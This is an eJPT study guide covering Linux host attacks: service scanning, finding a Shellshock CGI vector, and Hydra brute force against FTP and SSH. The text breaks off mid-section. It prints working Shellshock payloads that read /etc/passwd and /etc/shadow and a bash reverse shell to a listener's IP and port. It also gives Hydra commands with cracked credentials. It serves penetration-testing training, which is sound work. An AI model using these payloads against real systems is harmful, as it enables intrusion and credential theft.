# eJPT Study Guide: Module 4.1.2 System/Host Based Attacks (Linux)

Source: INE eJPT course, module "4.1.2 Host and Network Penetration
Testing: System/Host Based Attacks (Linux)".

Order of blocks follows the order of the course screenshots, pages 1 to 26.
Module 4.1.1 covered the Windows half. This is the Linux half.

## 1. Module at a Glance

**Module name:** 4.1.2 Host and Network Penetration Testing: System/Host
Based Attacks (Linux).

**Exam domains fed:**

- Host and Network Penetration Testing (35 percent): this is the module's
  home domain. Every technique here is either initial access to a Linux
  host or privilege escalation on it.
- Host and Network Auditing (25 percent): the same services (Apache, SSH,
  FTP, Samba) are what you audit for weak passwords, missing patches, and
  loose file permissions.
- Assessment Methodologies (25 percent): the order of work is the
  methodology. Scan, identify the service, match it to a weakness,
  exploit, escalate, dump hashes, crack them.

**What the exam expects from this module:** you find a Linux host, you get
a shell on it, you become root, and you read the flag or the hash. The
exam does not ask you to name a CVE from memory. It asks you to run the
right command against the right port and read the output correctly.

**The 10 things to remember most:**

1. Linux attacks are service attacks first. Apache on 80/443, SSH on 22,
   FTP on 21, Samba on 445. Find the service, then find its weakness.
2. Shellshock is a Bash bug reached through CGI. The payload travels in an
   HTTP header, not in the URL.
3. Hydra is one tool for FTP, SSH, and SMB. Only the service keyword at the
   end of the command changes.
4. Samba is SMB on Linux. Your three tools are smbmap, smbclient, and
   enum4linux.
5. Kernel exploitation is a five-step loop: identify the kernel, run a
   suggester, download the exploit, compile it, transfer and run it.
6. Dirty COW (CVE-2016-5195) writes to files marked read-only. The 40839
   exploit uses that to add a new root user called firefart.
7. A cron job runs as the user who owns it. A root cron job that runs a
   world-writable script is a root shell on a timer.
8. SUID runs a binary as its owner. If the binary calls another program by
   a relative name, your PATH decides which program runs.
9. `/etc/shadow` is root-only. `/etc/passwd` is world-readable and the
   number after the first `$` tells you the hash algorithm.
10. ProFTPD 1.3.3c shipped with a backdoor. One command to port 21 gives a
    root shell, no credentials needed.

**Skill checklist (I can ...):**

- I can list the four services this module attacks and their default ports.
- I can explain what CGI is and why it turns Shellshock into remote code
  execution.
- I can read a web page source and spot a CGI script that takes input.
- I can confirm Shellshock with the Nmap http-shellshock script.
- I can exploit Shellshock by hand with a crafted HTTP header.
- I can brute force FTP, SSH, and SMB with Hydra and read the hits.
- I can enumerate Samba shares with smbmap and list them with smbclient.
- I can pull a file out of a share and read the flag inside it.
- I can enumerate users and shares with enum4linux.
- I can read a kernel version and pick a matching exploit.
- I can compile a C exploit on Kali and run it on the target.
- I can find root cron jobs and abuse a writable script they run.
- I can find SUID binaries and abuse one that calls a relative path.
- I can read `/etc/passwd` and `/etc/shadow` and identify the hash type.
- I can exploit the ProFTPD 1.3.3c backdoor with Metasploit.
- I can upgrade a plain shell to Meterpreter.
- I can dump Linux hashes with the hashdump post module.
- I can crack a SHA-512 hash with the crack_linux auxiliary module.

> **REMEMBER:** Every technique in this guide is for authorized labs and
> legal practice only. Use it on systems you own or have written
> permission to test.

## 2. Big Picture Map

Where this module sits in the pentest flow:

```text
+-------------+     +-------------+     +-------------+
| 1 Scope     |---->| 2 Recon     |---->| 3 Scan/enum |
+-------------+     +-------------+     +------+------+
                                               |
      +----------------------------------------+
      |
      v
+-------------+     +-------------+     +-------------+
| 4 Vuln      |---->| 5 Exploit   |---->| 6 Shell     |
|   assess    |     |  (module)   |     |             |
+-------------+     +-------------+     +------+------+
                                               |
      +----------------------------------------+
      |
      v
+-------------+     +-------------+     +-------------+
| 7 Privesc   |---->| 8 Loot      |---->| 9 Report    |
|  (module)   |     |             |     |             |
+-------------+     +-------------+     +-------------+
```

The two boxes marked "module" are where this material lives. Exploitation
gets you the first shell. Privilege escalation turns that shell into root.
Everything before them is finding the door. Everything after them is
proving what you found.

**The phases in this module's words:**

| Phase | What you do here | Tool |
|-------|------------------|------|
| Scan | Find open ports and versions | nmap -sV |
| Enumerate | List users, shares, scripts | enum4linux, smbmap |
| Exploit service | Weak password or known bug | Hydra, Metasploit |
| Exploit web | Shellshock through CGI | curl, nmap script |
| Escalate | Kernel, cron, SUID | suggester, gcc |
| Loot | Hashes, flags, files | hashdump, cat |
| Crack | Turn a hash into a password | crack_linux, john |

**Where this module sits in the course.** Module 4.1.1 covered Windows
host attacks: IIS and WebDAV, SMB and PsExec, RDP, WinRM, UAC, tokens,
Mimikatz, pass-the-hash. This module covers the Linux equivalents: Apache
and Shellshock, SSH and FTP brute force, Samba, kernel exploits, cron,
SUID, and Linux hash dumping. The exam treats them as one domain, so learn
the shape they share: find a service, abuse it, escalate, dump, crack.

**The shape they share:**

1. A service is exposed and either has weak credentials or a known bug.
2. You get a low-privilege shell, often as `www-data` or a normal user.
3. You enumerate the local system for a way up: kernel version, cron
   jobs, SUID files, readable config.
4. You become root.
5. You read `/etc/shadow`, crack the hashes, and reuse the password.

## 3. Concept-by-Concept Guide

### 3.1 Frequently Exploited Linux Services

**In one line:** Linux servers expose a small, predictable set of services,
and each one is a known way in.

**Theory in simple words.** Linux is a free and open source operating
system. It is two pieces joined together: the Linux kernel, written by
Linus Torvalds, and the GNU toolkit, a collection of software and
utilities started by Richard Stallman. That combination is why people say
GNU/Linux. Linux runs on phones, laptops, and most of the internet's
servers, but this module cares about one use case: the server.

A server is a machine whose job is to answer requests from other machines.
To do that it runs services: a web server answers HTTP, SSH answers remote
logins, FTP moves files, Samba shares folders with Windows machines. Each
service listens on a port and accepts input from the network. That is the
definition of an attack surface: a program that must accept input from
strangers in order to do its job.

Analogy: a hotel has a front desk, a kitchen door, a loading bay, and a
staff entrance. Each one exists because the hotel must serve guests. Each
one is also a way in if the lock is weak. A Linux server is the same. The
services are not mistakes. They are the job. Your task is to find the one
with the weak lock.

**How it works:**

1. You scan the host and see which ports are open.
2. Each open port maps to a service, and the service banner often gives a
   name and version.
3. You compare that name and version to what you know: default
   credentials, anonymous access, a public exploit, a brute-forceable
   login.
4. You pick the cheapest path. A weak password is cheaper than a kernel
   exploit.
5. You exploit it and land a shell as whatever user the service runs as.

**The four services in the notes:**

| Service | Port | What it does | Usual way in |
|---------|------|--------------|--------------|
| Apache | 80/443 | Web server, runs CGI scripts | Shellshock via CGI |
| SSH | 22 | Encrypted remote shell | Password brute force |
| FTP | 21 | File transfer | Brute force, anonymous |
| Samba | 445 | SMB file sharing | Brute force, open shares |

The notes add that Apache accounts for over 80 percent of web servers
globally. That figure is from the course material and is higher than most
current surveys report, but the lesson stands: Apache is common enough
that a bug in it is worth knowing.

**Hands-on: reading the service table.**

The table above is the whole inventory for this module. Before you touch a
tool, be able to answer these four questions from memory:

- Which port does each service use?
- Which one gives a shell directly if you guess the password?
- Which one gives a shell only if a script is reachable?
- Which one gives files rather than a shell?

Answers: SSH and FTP give a shell or files with a password. Samba gives
files and sometimes command execution. Apache gives nothing until you find
a CGI script, and then Shellshock gives everything.

**Hands-on: confirming a service with nmap.**

The notes use `nmap -sV` several times. You saw it in module 1.2, so here
is the short version only. `-sV` asks Nmap to probe the open port and
print the service name and version.

```bash
nmap -sV 192.44.156.3
```

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD 1.3.3c
MAC Address: 02:42:C0:2C:9C:03 (Unknown)
Service Info: OS: Unix
```

How to read it:

- `21/tcp open` is the port and its state. Open means something answered.
- `ftp` is Nmap's guess at the service.
- `ProFTPD 1.3.3c` is the banner. This is the valuable part. A version
  number is a search key.
- `Service Info: OS: Unix` tells you the target is not Windows, which
  tells you which half of your toolkit applies.

**Worked example.** You scan `10.10.10.15` and see ports 21, 22, and 80.
Port 21 says `vsftpd 3.0.3`, port 22 says `OpenSSH 8.2p1`, port 80 says
`Apache httpd 2.4.49`. You write down three candidate paths: FTP anonymous
login, SSH password brute force, and CVE-2021-41773 for that Apache
version. You try anonymous FTP first because it takes one command. If it
fails, you try the Apache path, because a public exploit beats guessing
passwords. You keep SSH brute force for last, because it is slow and
noisy.

**Lab question angle:** "Which service is running on port 21 and what
version?" You answer with the banner from `nmap -sV`. "Which service
should you attack first?" You answer with the one that has the cheapest
path: anonymous access, a default credential, or a version with a public
exploit.

**Why it works and how defenders stop it:** a server must accept
connections to be useful, so the surface cannot be zero. Defenders shrink
it by disabling services they do not need, binding the rest to localhost
or a management network, patching versions with known bugs, and enforcing
strong passwords so brute force fails.

**Memory aid:** Four doors, four numbers: web 80, shell 22, files 21,
shares 445.

### 3.2 Shellshock: The Bug in Bash

**In one line:** Shellshock is a flaw in Bash that runs commands hidden
after a function definition, and on a web server it is reached through a
CGI script.

**Theory in simple words.** Bash is the default command shell on most
Linux systems. A shell is the program that reads your typed commands and
runs them. Bash also lets you define functions, which are named blocks of
commands you can call later. The syntax for defining one looks like this:
`name() { commands; }`.

The bug is in how Bash parsed a function definition it received from its
environment. If the definition was followed by extra text, Bash ran that
extra text as a command instead of ignoring it. The trigger string in the
notes is `() { :; };` which is an empty function followed by a semicolon.
Anything after that semicolon executed.

Analogy: a form asks for your name. You write "Aniket" and then, on the
same line, "and also open the cash drawer". A correct clerk reads only the
name. The buggy clerk reads the whole line and opens the drawer. Bash was
the buggy clerk.

The CVE is CVE-2014-6271, disclosed on 24 September 2014. It only affects
Linux and other Unix-like systems, because Windows does not use Bash. On a
web server, the reachable path is CGI.

CGI stands for Common Gateway Interface. It is a rule that lets a web
server run a program and send its output back to the browser. When a
request arrives for a CGI script, Apache starts a new process, runs the
script with Bash, and passes the request details in environment variables.
Those variables include the headers the client sent. That is the bridge:
an HTTP header becomes an environment variable, and an environment
variable reaches Bash.

**How it works:**

1. Apache receives a request for a CGI script, for example
   `/gettime.cgi`.
2. Apache builds an environment for the script. Each HTTP header becomes a
   variable such as `HTTP_USER_AGENT`.
3. Apache starts Bash to run the script.
4. Bash reads its environment, including the header value you control.
5. If that value starts with a function definition and continues with
   commands, vulnerable Bash runs the commands.
6. The command output goes into the response, so you read it in your
   browser or terminal.

**Hands-on: spotting the vulnerable pattern.**

The notes show the page source of the target. The important part is a
script that calls a CGI file every second:

```text
xhttp.open("GET", "/gettime.cgi", true);
xhttp.send();
```

This tells you three things. The site uses JavaScript to fetch a file
named `gettime.cgi`. The `.cgi` extension means Apache runs it through
CGI. A CGI script is executed by Bash, so the Shellshock path exists. You
now have a URL to test.

**Worked example.** You browse `http://10.10.10.5/` and view source. You
see `gettime.cgi`. You request `http://10.10.10.5/gettime.cgi` directly
and get the current time back. That confirms the script runs and returns
output. You now send the same request with a crafted `User-Agent` header
and read the command output in the response body.

**Lab question angle:** "Which CGI script on the target is vulnerable to
Shellshock?" You answer with the path you found in the page source, for
example `/gettime.cgi`. "Which CVE is this?" You answer CVE-2014-6271.

**Why it works and how defenders stop it:** the flaw is that Bash trusted
data from its environment and evaluated it. Defenders patch Bash, and
because CGI is the delivery path, they also stop using CGI for new code
and put the web server behind a rule that strips suspicious headers.

**Memory aid:** Shellshock is a shell that shocks you by running what
comes after the semicolon.

### 3.3 Shellshock: Finding the CGI Vector

**In one line:** before you can exploit Shellshock you need a URL that
reaches Bash, and the page source usually names it.

**Theory in simple words.** Shellshock is not exploitable against a static
HTML file. A static file is read from disk and sent. Nothing executes.
You need a script. On Apache the script must be handled by CGI, which
means the server starts a process for each request and that process is
Bash. The notes say it directly: you need "an input vector or script that
allows you to communicate with Bash", and on Apache "we can utilize any
legitimate CGI scripts accessible on the web server".

Analogy: a static page is a printed menu on the wall. A CGI script is a
waiter. You can only slip a note to the waiter, not to the menu.

**How it works:**

1. Fetch the site and read the source, not just the rendered page.
2. Look for script tags, form actions, and fetch calls that point at
   `.cgi`, `.sh`, `.pl`, or `.py` files.
3. Request the candidate URL directly and see whether it returns dynamic
   output.
4. If it returns output that changes, you have a live CGI script.
5. That URL becomes the target for the Nmap script and the manual header
   attack.

**Hands-on: reading the page source.**

The notes capture the source of `http://192.24.241.3/`. Here is the part
that matters, with the styling removed:

```text
<script>
setInterval(function() {
var xhttp = new XMLHttpRequest();
xhttp.onreadystatechange = function() {
if (this.readyState == 4 && this.status == 200) {
document.getElementById("output").innerHTML = this.responseText;
}
xhttp.open("GET", "/gettime.cgi", true);
xhttp.send();
}, 1000);
</script>
```

Part by part:

- `setInterval(..., 1000)` runs the inner function every 1000
  milliseconds, so the page refreshes the time once a second.
- `new XMLHttpRequest()` creates a background HTTP request object.
- `onreadystatechange` is the callback that fires when the request state
  changes.
- `readyState == 4` means the request finished. `status == 200` means the
  server said OK.
- `innerHTML = this.responseText` writes the server's reply into the page.
- `xhttp.open("GET", "/gettime.cgi", true)` is the request itself. The
  third argument `true` means asynchronous.
- `xhttp.send()` sends it.

How to read it: the page is a thin shell around one server call. The
server call is `/gettime.cgi`. Everything the page shows comes from that
script. If the script is vulnerable, the page is a command output window.

**Useful variations:**

- Search the source for `cgi`, `cgi-bin`, `sh`, `pl` with your browser
  find function, or save the page and run `grep -i cgi page.html`.
- Try the usual paths: `/cgi-bin/`, `/cgi-bin/test.cgi`, `/gettime.cgi`.
- Use a directory brute forcer to find scripts you cannot see in the
  source. Gobuster with a CGI-oriented wordlist is the standard approach.

```bash
gobuster dir -u http://192.24.241.3/ \
  -w /usr/share/wordlists/dirb/common.txt -x cgi,sh,pl
```

The `-x` flag adds extensions to every word, so `test` becomes `test.cgi`,
`test.sh`, and `test.pl`.

**Common mistakes and fixes:**

- Reading the rendered page instead of the source. Fix: use view-source or
  `curl -s http://target/ | grep -i cgi`.
- Assuming any `.cgi` file is vulnerable. Fix: request it and confirm it
  returns output. A 404 proves nothing.
- Forgetting the leading slash. Fix: the Nmap script argument wants the
  full path from the root, for example `/gettime.cgi`.

**Worked example.** You fetch `http://10.10.10.5/` with `curl -s` and pipe
it to `grep -i "\.cgi"`. You get one line: `xhttp.open("GET",
"/gettime.cgi", true);`. You request `/gettime.cgi` and see a timestamp.
You now have a confirmed CGI endpoint and a confirmed dynamic response.
That is your vector.

**Lab question angle:** "What is the full path of the CGI script on the
target?" You answer with the path from the source, for example
`/gettime.cgi`. "How do you know it is CGI?" You answer that the extension
and the server behaviour show Apache executes it per request.

**Why it works and how defenders stop it:** CGI hands request data to a
shell, so any bug in that shell becomes remotely reachable. Defenders
disable CGI where it is not needed, run CGI scripts under a restricted
user, and patch Bash.

**Memory aid:** No CGI, no Shellshock. Find the script first.

### 3.4 Shellshock: Detection with Nmap

**In one line:** the `http-shellshock` Nmap script sends the malicious
header for you and tells you whether the target executed it.

**Theory in simple words.** You could test Shellshock by hand, but Nmap
already has a script that does it correctly, including the exact header
format and a check that proves execution rather than assuming it. The
script is `http-shellshock`. You give it the path of the CGI script with
the `http-shellshock.uri` argument.

Analogy: a smoke detector. You do not need to understand the chemistry of
smoke to trust the alarm, but you do need to point it at the right room.
The `uri` argument is pointing it at the right room.

**How it works:**

1. Nmap connects to the web port and requests the URI you supplied.
2. It sends a request with a header containing the Shellshock payload.
3. The payload asks the target to run a harmless command and echo a
   marker.
4. If the marker appears in the response, the target executed the
   command.
5. Nmap prints VULNERABLE with the CVE and references.

**Hands-on: the detection command.**

```bash
nmap -sV 192.24.241.3 --script=http-shellshock \
  --script-args "http-shellshock.uri=/gettime.cgi"
```

Part by part:

- `nmap` is the scanner.
- `-sV` enables version detection, so you also learn the Apache version.
- `192.24.241.3` is the target. Use the IP or a hostname.
- `--script=http-shellshock` runs only that NSE script. NSE means Nmap
  Scripting Engine.
- `--script-args` passes arguments to the script.
- `"http-shellshock.uri=/gettime.cgi"` sets the path the script requests.
  The quotes keep the whole assignment as one argument.

Sample output from the notes:

```text
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.6 ((Unix))
|_http-server-header: Apache/2.4.6 (Unix)
| http-shellshock:
|   VULNERABLE:
|   HTTP Shellshock vulnerability
|     State: VULNERABLE (Exploitable)
|     IDs:  CVE:CVE-2014-6271
|     This web application might be affected by the vulnerability known
|     as Shellshock. It seems the server is executing commands injected
|     via malicious HTTP headers.
|     Disclosure date: 2014-09-24
```

How to read it:

- `80/tcp open http` confirms the web port.
- `Apache httpd 2.4.6` is the version. Old, and consistent with a
  vulnerable build.
- `VULNERABLE` and `State: VULNERABLE (Exploitable)` are the verdict. The
  word "Exploitable" means the script confirmed command execution, not
  just a version match.
- `IDs: CVE:CVE-2014-6271` is the identifier you write in the report.
- The references are for the report's evidence section.

**Useful variations:**

- Test several paths in one run by repeating the script argument.
- If the script reports NOT VULNERABLE but you suspect the path is wrong,
  try `/cgi-bin/` paths and the exact path from the source.
- Add `-p 80,443` to limit the scan when the host has many ports.

**Common mistakes and fixes:**

- Passing the URI without a leading slash. Fix: always `/gettime.cgi`,
  never `gettime.cgi`.
- Forgetting the quotes around the script argument. Fix: quote the whole
  `key=value` pair.
- Running the script against the site root. Fix: point it at the CGI file,
  because the root is usually a static page.

**Worked example.** You run the command above against `10.10.10.5`. Nmap
prints VULNERABLE with CVE-2014-6271. You write down the URL, the CVE, and
the Apache version. You now have three facts for the report and a green
light to exploit.

**Lab question angle:** "Confirm whether the target is vulnerable to
Shellshock and give the CVE." You answer with the script output and
CVE-2014-6271. "Which URI did you test?" You answer with the path you
passed in `http-shellshock.uri`.

**Why it works and how defenders stop it:** the script succeeds because
the server executes attacker-controlled header data. Defenders patch
Bash, which removes the behaviour entirely, and remove CGI scripts that
are no longer needed.

**Memory aid:** `http-shellshock` plus `uri` equals a yes or no answer.

### 3.5 Shellshock: Manual Exploitation

**In one line:** you send one HTTP request whose `User-Agent` header
contains the trigger string plus your command, and the response body
contains the command output.

**Theory in simple words.** The Nmap script proves the bug exists. Manual
exploitation proves you understand it and gives you a shell. The idea is
simple: any HTTP header the server passes into the CGI environment can
carry the payload. `User-Agent` is the usual choice because every request
has one and servers rarely strip it.

Analogy: the Nmap script knocked on the door and shouted "is anyone
vulnerable?". Manual exploitation is walking in and reading the filing
cabinet.

**How it works:**

1. You pick a header the server forwards to CGI. `User-Agent` is standard.
2. You set its value to `() { :; };` followed by your command.
3. Apache puts that value into the environment as `HTTP_USER_AGENT`.
4. Bash parses the environment, sees a function definition, and runs what
   follows the semicolon.
5. The command output is written to standard output, which CGI sends back
   as the response body.
6. You read the output in the HTTP response.

**Hands-on: the raw request from the notes.**

```text
GET /gettime.cgi HTTP/1.1
Host: 192.24.241.3
User-Agent: () { :; }; echo; echo; /bin/bash -c 'cat /etc/passwd'
Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
```

The response from the notes:

```text
HTTP/1.1 200 OK
Date: Sat, 01 Jan 2022 22:43:46 GMT
Server: Apache/2.4.6 (Unix)
Connection: close
Content-Length: 957

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:
/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
libuuid:x:100:101::/var/lib/libuuid:
syslog:x:101:104::/home/syslog:/bin/false
```

The `gnats` line is wrapped here for width. In the original it is one
line.

Part by part of the payload:

- `() { :; }` defines a function with no name and an empty body. `:` is
  the shell builtin that does nothing.
- `;` ends the definition. Everything after it is the injected part.
- `echo;` prints a newline. It closes the header line cleanly.
- `echo;` prints a second newline. That produces the blank line that
  separates headers from body, so your output starts at the top of the
  body instead of being glued to the last header.
- `/bin/bash -c 'cat /etc/passwd'` runs a fresh Bash with one command.
  Using the full path avoids depending on the PATH of the CGI process.

How to read `/etc/passwd`:

- Seven fields separated by colons: username, password placeholder, UID,
  GID, description, home directory, login shell.
- The `x` in field two means the real hash is in `/etc/shadow`.
- `root:x:0:0` is the root account. UID 0 is what "root" means.
- `www-data:x:33:33` is the web server user. If you get a shell from this
  bug, this is who you are.
- Accounts ending in `/usr/sbin/nologin` or `/bin/false` cannot log in
  interactively. Ignore them when hunting for a pivot.
- Accounts ending in `/bin/bash` or `/bin/sh` can log in. Those are your
  targets for password reuse.

**Useful variations:**

The same request with curl, which is faster to repeat:

```bash
curl -s http://192.24.241.3/gettime.cgi \
  -H "User-Agent: () { :; }; echo; echo; /bin/bash -c 'id'"
```

`-s` hides the progress meter. `-H` adds a header. Change the command
inside the single quotes to run anything.

A reverse shell variation. Start a listener first with
`nc -lvnp 4444`, then send:

```bash
curl -s http://192.24.241.3/gettime.cgi \
  -H "User-Agent: () { :; }; /bin/bash -c \
  'bash -i >& /dev/tcp/10.10.14.2/4444 0>&1'"
```

`/dev/tcp/10.10.14.2/4444` is a Bash feature that opens a TCP connection
without needing Netcat on the target. `>&` sends both stdout and stderr
to it. `0>&1` connects stdin to the same stream.

A file read variation, useful when you want one specific file:

```bash
curl -s http://192.24.241.3/gettime.cgi \
  -H "User-Agent: () { :; }; /bin/bash -c 'cat /etc/shadow'"
```

**Common mistakes and fixes:**

- Forgetting the space after the semicolon. Fix: `() { :; }; command`, not
  `() { :; };command`. Some builds tolerate it, many do not.
- Using double quotes around the payload in curl. Fix: single quotes
  outside, so Bash on your machine does not expand `$` or `!`.
- Expecting output when the script ignores headers. Fix: try other
  headers such as `Referer` or `Cookie`.
- Sending the payload to a static page. Fix: send it to the `.cgi` URL.

**Worked example.** You have `/gettime.cgi` on `10.10.10.5`. You run the
curl command with `id`. The response body is
`uid=33(www-data) gid=33(www-data) groups=33(www-data)`. You now know the
web user and that command execution works. You send a reverse shell
payload, catch it with `nc -lvnp 4444`, and land as `www-data`. Next step
is privilege escalation, which is blocks 3.12 to 3.18.

**Lab question angle:** "What user does the web server run as?" You answer
from `id` in the response, usually `www-data`. "What is the full path of
the file you read?" You answer `/etc/passwd`. "Give the flag from
`/root/flag`." You send `cat /root/flag` and read the body.

**Why it works and how defenders stop it:** the server trusts a header as
data, and Bash evaluates it as code. Defenders patch Bash, disable CGI,
and strip headers at the reverse proxy.

**Memory aid:** Trigger, semicolon, command. `() { :; }; id`.

### 3.6 FTP and Hydra Brute Force

**In one line:** FTP asks for a username and password, so you try a list
of each until one pair works.

**Theory in simple words.** FTP stands for File Transfer Protocol. It uses
TCP port 21 for the control channel, which carries commands and replies,
and a second connection for the actual data. It moves files between a
client and a server in both directions. It is also commonly used to upload
files to and from a web server's directory, which is why a weak FTP
password often becomes a web shell.

FTP authentication needs a username and a password. That makes it a
brute-force target: a program can try thousands of pairs quickly. Some
servers also allow anonymous access, which means anyone can log in with
the username `anonymous` and any password. The notes call this out because
it is the cheapest possible win.

Analogy: FTP is a courier desk. You give a name and a password, and the
clerk hands you the parcels. Brute force is trying every name and password
combination at the desk until the clerk nods. Anonymous access is a desk
with no clerk at all.

**How it works:**

1. You confirm port 21 is open and the service is FTP.
2. You collect candidate usernames, usually from enumeration or a
   wordlist.
3. You collect candidate passwords, usually a common-passwords wordlist.
4. Hydra pairs every username with every password and tries them.
5. Each success is printed as a hit with host, login, and password.
6. You log in with a hit and look for files worth taking.

**Hands-on: Hydra.**

Hydra is a fast network login cracker. It supports dozens of protocols
and ships with Kali at `/usr/bin/hydra`. You use it because it handles
parallel connections, retries, and per-protocol quirks that a hand-written
loop would get wrong.

The command from the notes:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  192.93.66.3 -t 4 ftp
```

Part by part:

- `hydra` is the program.
- `-L` takes a file of usernames. Capital L means list.
- `-P` takes a file of passwords. Capital P means list.
- The two paths are Metasploit's bundled wordlists. `common_users.txt` has
  7 names, `unix_passwords.txt` has 1009 passwords.
- `192.93.66.3` is the target.
- `-t 4` runs 4 parallel tasks. Each task is one login attempt at a time.
- `ftp` is the service module. It tells Hydra which protocol to speak.

Sample output from the notes:

```text
Hydra v8.8 (c) 2019 by van Hauser/THC
Hydra starting at 2022-01-01 23:13:09
[DATA] max 4 tasks per 1 server, overall 4 tasks, 7063 login tries
(1:7/p:1009), ~1766 tries per task
[DATA] attacking ftp://192.93.66.3:21/
[21][ftp] host: 192.93.66.3   login: sysadmin   password: 654321
[21][ftp] host: 192.93.66.3   login: rooty   password: qwerty
[21][ftp] host: 192.93.66.3   login: demo   password: butterfly
[STATUS] 3052.00 tries/min, 3052 tries in 00:01h, 4011 to do in 00:02h
[21][ftp] host: 192.93.66.3   login: auditor   password: chocolate
[21][ftp] host: 192.93.66.3   login: anon'   password: purple
[21][ftp] host: 192.93.66.3   login: administrator   password: tweety
[STATUS] 3027.50 tries/min, 6055 tries in 00:02h, 1008 to do in 00:01h
[21][ftp] host: 192.93.66.3   login: diag   password: tigger
1 of 1 target successfully completed, 7 valid passwords found
```

How to read it:

- `7063 login tries (1:7/p:1009)` is 7 usernames times 1009 passwords.
  Hydra tells you the size of the job before it starts.
- `[21][ftp]` means port 21, service FTP.
- `login:` and `password:` are the working pair. Copy both.
- `[STATUS]` lines are progress, not results. Ignore them when collecting
  hits.
- `7 valid passwords found` is the summary. Seven of the seven users had a
  weak password.
- The `anon'` entry has a trailing apostrophe. That is how the notes show
  it, probably a display artefact of the source, but treat the username
  exactly as printed when you try it.

**Useful variations:**

- Single username, list of passwords:
  `hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.10.10.5 ftp`
- Single username and single password, to test one pair:
  `hydra -l admin -p password1 10.10.10.5 ftp`
- Anonymous check without Hydra: `ftp 10.10.10.5` then log in as
  `anonymous` with any email as the password.
- Save hits to a file: add `-o ftp_hits.txt`.

**Common mistakes and fixes:**

- Mixing up `-l` and `-L`. Fix: lowercase is one value, uppercase is a
  file. The same rule applies to `-p` and `-P`.
- Setting `-t` too high on FTP. Fix: keep it at 4 or lower. Many FTP
  servers drop connections above that.
- Forgetting the service keyword. Fix: the command must end with `ftp`,
  `ssh`, or `smb`. Without it Hydra does not know what to speak.
- Ignoring the `hydra.restore` file. Fix: if a run is interrupted, resume
  with `hydra -R` instead of starting over.

**Worked example.** You scan `10.10.10.5`, see port 21 open with
`vsftpd 3.0.3`, and run Hydra with the two Metasploit wordlists. You get
`ftpuser:football`. You log in with `ftp 10.10.10.5`, list the directory,
and find `backup.zip`. You download it with `get backup.zip`, unzip it
locally, and find a config file with database credentials. That is a
lateral move into the web application.

**Lab question angle:** "Find valid FTP credentials on the target." You
run Hydra and report the pair. "What is the flag in the FTP root?" You log
in, `ls`, `get` the file, and `cat` it.

**Why it works and how defenders stop it:** people reuse short passwords,
and FTP has no lockout by default. Defenders disable FTP, move to SFTP,
enforce long passwords, and rate-limit failed logins.

**Memory aid:** Capital letter, file. Small letter, single value.

### 3.7 SSH and Hydra Brute Force

**In one line:** SSH is the encrypted login service on port 22, and when
it allows password login, Hydra can guess it.

**Theory in simple words.** SSH stands for Secure Shell. It is a remote
administration protocol that encrypts everything between client and
server, and it replaced Telnet, which sent everything in clear text. It
uses TCP port 22 by default, but like any service it can be moved to
another port.

SSH authentication has two modes. Username and password is the one you
can brute force. Key-based authentication uses a private key on the client
and a public key on the server, and there is no password to guess. The
notes list both, and the distinction matters: if the server only allows
keys, Hydra will run forever and find nothing.

Analogy: Telnet is shouting your password across a crowded room. SSH is
passing a sealed envelope. Brute force still works on the envelope if the
password written inside is weak.

**How it works:**

1. You confirm port 22 is open and the banner says SSH.
2. You check whether password authentication is allowed. A login attempt
   that asks for a password is a good sign.
3. You run Hydra with a username list and a password list.
4. Hydra opens a real SSH session for each attempt, so it is slower than
   FTP.
5. Each hit prints host, login, and password.
6. You log in with `ssh user@target` and continue on the host.

**Hands-on: the command.**

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/common_passwords.txt \
  192.156.211.3 -t 4 ssh
```

Part by part:

- `-L` is the username file, same as before.
- `-P` is the password file. This one is `common_passwords.txt`, a shorter
  list than `unix_passwords.txt`.
- `192.156.211.3` is the target.
- `-t 4` is four parallel tasks. SSH tolerates a few, but high values
  trigger rate limits.
- `ssh` is the service module.

Sample output from the notes:

```text
Hydra v9.0 (c) 2019 by van Hauser/THC
Hydra starting at 2022-01-01 23:55:07
[DATA] max 4 tasks per 1 server, overall 4 tasks, 350 login tries
(1:7/p:50), ~88 tries per task
[DATA] attacking ssh://192.156.211.3:22/
[22][ssh] host: 192.156.211.3   login: sysadmin   password: hailey
[STATUS] 74.00 tries/min, 74 tries in 00:01h, 276 to do in 00:04h
[22][ssh] host: 192.156.211.3   login: rooty   password: pineapple
[22][ssh] host: 192.156.211.3   login: demo   password: butterfly1
[STATUS] 62.33 tries/min, 187 tries in 00:03h, 163 to do in 00:03h
[22][ssh] host: 192.156.211.3   login: auditor   password: xbox360
[22][ssh] host: 192.156.211.3   login: anon'   password: 741852963
[WARNING] The session file ./hydra.restore was written.
Type "hydra -R" to resume session.
```

How to read it:

- `350 login tries (1:7/p:50)` is 7 usernames times 50 passwords.
- `74.00 tries/min` is much slower than FTP's 3052 per minute. SSH does
  real cryptographic handshakes, so it is slow by design.
